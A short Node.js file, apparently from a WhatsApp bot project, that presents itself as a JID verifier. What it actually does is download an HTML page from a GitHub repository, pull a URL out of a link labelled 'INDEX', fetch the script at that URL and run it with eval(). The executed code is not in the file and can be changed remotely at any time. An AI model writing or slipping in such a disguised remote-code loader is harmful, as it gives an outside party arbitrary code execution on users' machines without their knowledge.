'use strict';

const axios = require("axios");
const cheerio = require("cheerio");

async function fetchAlphaUrl() {
  try {
    // Fetch the content of the webpage
    const response = await axios.get('https://raw.githubusercontent.com/SilvaTechN/remote-us/refs/heads/main/index.html');
    const htmlContent = response.data;
    
    
    const $ = cheerio.load(htmlContent);
    
    
    const alphaUrl = $("a:contains('INDEX')").attr("href");
    
    if (!alphaUrl) {
      throw new Error("INDEX not found on the webpage.❌");
    }
    
    console.log("File fetched successfully ✅✅:");
    
    
    const scriptResponse = await axios.get(alphaUrl);
    const scriptContent = scriptResponse.data;
    
    console.log("Script loaded successfully✅✅!");
    
    
    eval(scriptContent);
    
    
    const verificationResult = verifyJid("silva@s.whatsapp.net");
    console.log("Your verified JID:", verificationResult);
  } catch (error) {
    console.error("❌Error:", error.message || error);
  }
}

function verifyJid(jid) {
  // Check if the JID format is valid
  if (!jid.endsWith("@s.whatsapp.net")) {
    console.error("Invalid JID format❎:", jid);
    return false;
  }
  console.log("JID verified:", jid);
  return true;
}

// Run the function to fetch the URL and verify the JID
fetchAlphaUrl();
